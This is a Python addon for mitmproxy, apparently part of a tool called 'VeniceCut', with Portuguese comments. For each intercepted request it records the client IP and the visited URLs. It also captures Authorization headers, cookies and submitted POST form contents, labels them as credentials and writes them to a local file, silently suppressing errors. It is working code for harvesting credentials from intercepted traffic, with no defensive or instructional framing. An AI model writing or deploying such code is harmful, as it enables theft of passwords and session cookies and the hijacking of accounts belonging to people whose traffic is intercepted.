# addon do mitmproxy usado pelo VeniceCut
import json
import os
import time

from mitmproxy import http

ARQ = os.environ.get("VC_URLS", "proxy_urls.jsonl")


def _grava(obj):
    try:
        with open(ARQ, "a", encoding="utf-8") as f:
            f.write(json.dumps(obj) + "\n")
    except Exception:
        pass


def request(flow: http.HTTPFlow) -> None:
    try:
        ip = flow.client_conn.peername[0]
        host = flow.request.pretty_host
        acc = (flow.request.headers.get("accept") or "").lower()
        if "text/html" in acc and flow.request.method in ("GET", "POST"):
            _grava({"tipo": "url", "ts": time.time(), "ip": ip,
                    "host": host, "url": flow.request.pretty_url})
        auth = flow.request.headers.get("authorization")
        if auth:
            _grava({"tipo": "cred", "ts": time.time(), "ip": ip,
                    "tipo_cred": "basic " + host, "dado": auth[:400]})
        cookie = flow.request.headers.get("cookie")
        if cookie:
            _grava({"tipo": "cred", "ts": time.time(), "ip": ip,
                    "tipo_cred": "cookie " + host, "dado": cookie[:400]})
        if flow.request.method == "POST":
            form = flow.request.urlencoded_form
            if form:
                texto = "&".join(f"{k}={v}" for k, v in form.items())
                if len(texto) < 2000:
                    _grava({"tipo": "cred", "ts": time.time(), "ip": ip,
                            "tipo_cred": "form " + host, "dado": texto})
    except Exception:
        pass